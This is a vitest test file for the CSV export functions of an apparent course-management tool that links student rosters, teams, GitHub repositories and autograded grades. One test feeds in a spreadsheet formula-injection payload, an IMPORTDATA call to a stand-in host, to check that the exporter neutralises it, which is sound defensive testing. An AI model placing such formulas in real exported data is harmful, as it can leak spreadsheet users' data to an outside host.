import { describe, expect, it } from 'vitest'

import { gradesCsv, groupGradeStudents, studentsCsv, teamsCsv, toCsv } from '@/lib/csv'

describe('toCsv', () => {
  it('quotes every field and doubles the quotes inside one', () => {
    expect(toCsv([['0104001', 'Pérez, "Juan"']])).toBe('"0104001","Pérez, ""Juan"""\n')
  })

  it('defuses a field a spreadsheet would run as a formula', () => {
    expect(toCsv([['=IMPORTDATA("https://x/?"&A2)', '+1', '-1', '@SUM(A1)', '\t=1']])).toBe(
      `"'=IMPORTDATA(""https://x/?""&A2)","'+1","'-1","'@SUM(A1)","'\t=1"\n`,
    )
  })

  it('leaves a formula character alone when it is not the first one', () => {
    expect(toCsv([['Equipo =1', 'a-b', '0.5']])).toBe('"Equipo =1","a-b","0.5"\n')
  })
})

describe('teamsCsv', () => {
  const member = (userId: number, githubLogin: string | null) => ({
    userId,
    githubLogin,
    githubAvatarUrl: null,
  })

  it('writes one row per member, then the students on no team', () => {
    const csv = teamsCsv(
      {
        teams: [
          {
            id: 1,
            title: 'Distreet boys',
            slug: 'distreet-boys',
            members: [member(10, 'lazcanoluca'), member(11, 'sinpadron')],
            status: 'completed',
            repoId: 500,
          },
          // Accepted but its repository is not there yet
          {
            id: 2,
            title: 'threads',
            slug: 'threads',
            members: [member(12, 'otro')],
            status: 'creating_repo',
            repoId: null,
          },
          // Its last member was removed by the teacher
          { id: 3, title: 'vacío', slug: 'vacio', members: [], status: 'unaccepted', repoId: null },
        ],
        identifiers: new Map([
          [10, '104001'],
          [12, '104003'],
        ]),
        studentsNotOnTeam: [{ identifier: '104002', githubLogin: null }],
      },
      new Map([
        [
          500,
          {
            id: 500,
            fullName: 'fiubaTA050-labs/2026a-tp1-distreet-boys',
            htmlUrl: 'https://github.com/fiubaTA050-labs/2026a-tp1-distreet-boys',
            latestCommitAt: null,
            commitCount: 0,
          },
        ],
      ]),
    )

    expect(csv.trimEnd().split('\n')).toEqual([
      '"group_name","roster_identifier","github_username","student_repository_name","student_repository_url"',
      '"Distreet boys","104001","lazcanoluca","2026a-tp1-distreet-boys","https://github.com/fiubaTA050-labs/2026a-tp1-distreet-boys"',
      '"Distreet boys","","sinpadron","2026a-tp1-distreet-boys","https://github.com/fiubaTA050-labs/2026a-tp1-distreet-boys"',
      '"threads","104003","otro","",""',
      '"vacío","","","",""',
      '"","104002","","",""',
    ])
  })
})

describe('studentsCsv', () => {
  it('writes the roster, then the accounts with no entry, without a team column', () => {
    const csv = studentsCsv(
      {
        entries: [
          { entryId: 1, identifier: '104001', githubLogin: 'lazcanoluca', state: 'accepted', repoId: 500 },
          { entryId: 2, identifier: '104002', githubLogin: null, state: 'not_joined', repoId: null },
        ],
        unlinkedAccounts: [{ userId: 9, githubLogin: 'sinpadron', repoId: 501 }],
      },
      new Map([
        [
          500,
          {
            id: 500,
            fullName: 'fiubaTA050-labs/2026a-tp0-lazcanoluca',
            htmlUrl: 'https://github.com/fiubaTA050-labs/2026a-tp0-lazcanoluca',
            latestCommitAt: null,
            commitCount: 0,
          },
        ],
        // 501 is missing: deleted, or the App lost access to it
      ]),
    )

    expect(csv.trimEnd().split('\n')).toEqual([
      '"roster_identifier","github_username","student_repository_name","student_repository_url"',
      '"104001","lazcanoluca","2026a-tp0-lazcanoluca","https://github.com/fiubaTA050-labs/2026a-tp0-lazcanoluca"',
      '"104002","","",""',
      '"","sinpadron","",""',
    ])
  })
})

describe('gradesCsv', () => {
  it('gives every member the team entrega, and a student on no team none', () => {
    const students = groupGradeStudents({
      teams: [
        {
          id: 1,
          title: 'Distreet boys',
          slug: 'distreet-boys',
          members: [
            { userId: 10, githubLogin: 'lazcanoluca', githubAvatarUrl: null },
            { userId: 11, githubLogin: 'sinpadron', githubAvatarUrl: null },
          ],
          status: 'completed',
          repoId: 500,
        },
        // A team with nobody in it has nobody to grade
        { id: 2, title: 'Vacío', slug: 'vacio', members: [], status: 'unaccepted', repoId: null },
      ],
      studentsNotOnTeam: [{ identifier: '100003', githubLogin: null }],
      identifiers: new Map([[10, '100001']]),
    })

    const csv = gradesCsv(students, new Map(), [
      {
        id: 1,
        title: null,
        deadlineAt: null,
        closedAt: new Date('2026-10-30T03:00:00Z'),
        resultsPublishedAt: new Date('2026-11-01T00:00:00Z'),
        autograded: true,
        exemptUntil: new Map(),
        byRepoId: new Map([
          [
            500,
            {
              sha: 'f'.repeat(40),
              submittedAt: new Date('2026-10-29T12:00:00Z'),
              late: false,
              lateJustified: false,
              autograderStatus: 'succeeded' as const,
              score: 10,
              maxScore: 10,
              testsPassed: 4,
              testsTotal: 4,
              hasFeedback: false,
            },
          ],
        ]),
      },
    ])

    const team = `"","","2026-10-30T00:00:00-03:00","2026-10-29T09:00:00-03:00","${'f'.repeat(40)}","0","false","","succeeded","10","10","4","4","true","false"`
    expect(csv.split('\n').slice(1, -1)).toEqual([
      `"100001","lazcanoluca","Distreet boys","",${team}`,
      `"","sinpadron","Distreet boys","",${team}`,
      '"100003","","","","","","2026-10-30T00:00:00-03:00","","","","","","","","","","","true",""',
    ])
  })

  it('writes one row per student when the assignment has no entregas', () => {
    const csv = gradesCsv(
      [{ identifier: '100001', githubLogin: 'ana', groupName: '', repoId: null }],
      new Map(),
      [],
    )
    expect(csv.split('\n')[1]).toBe(`"100001","ana","",""${',""'.repeat(15)}`)
  })

  describe('days_late', () => {
    const deadline = new Date('2026-09-11T23:59:00-03:00')

    function daysLateFor(submittedAt: Date): string {
      const csv = gradesCsv(
        [{ identifier: '100001', githubLogin: 'ana', groupName: '', repoId: 1 }],
        new Map(),
        [
          {
            id: 1,
            title: '2A',
            deadlineAt: deadline,
            closedAt: null,
            resultsPublishedAt: null,
            autograded: false,
            exemptUntil: new Map(),
            byRepoId: new Map([
              [
                1,
                {
                  sha: 'a'.repeat(40),
                  submittedAt,
                  late: submittedAt > deadline,
                  lateJustified: false,
                  autograderStatus: null,
                  score: null,
                  maxScore: null,
                  testsPassed: null,
                  testsTotal: null,
                  hasFeedback: false,
                },
              ],
            ]),
          },
        ],
      )
      // days_late is the 10th column
      return csv.split('\n')[1].split('","')[9]
    }

    const after = (ms: number) => new Date(deadline.getTime() + ms)
    const MINUTE = 60_000
    const DAY = 24 * 60 * MINUTE

    it('is above 0 for any submission the site calls Tarde, however small', () => {
      expect(daysLateFor(after(MINUTE))).toBe('0.0006944444')
      expect(daysLateFor(after(1000))).toBe('0.0000115741')
      // `String(days)` would write this one as 1.1574074074074074e-8
      expect(daysLateFor(after(1))).toBe('0.0000000116')
    })

    it('leaves rounding to the spreadsheet: exact days stay exact, the rest unrounded', () => {
      expect(daysLateFor(after(2 * DAY))).toBe('2')
      expect(daysLateFor(after(2 * DAY + 7 * MINUTE))).toBe('2.0048611111')
    })

    it('is 0 on time', () => {
      expect(daysLateFor(deadline)).toBe('0')
      expect(daysLateFor(after(-DAY))).toBe('0')
    })
  })
})
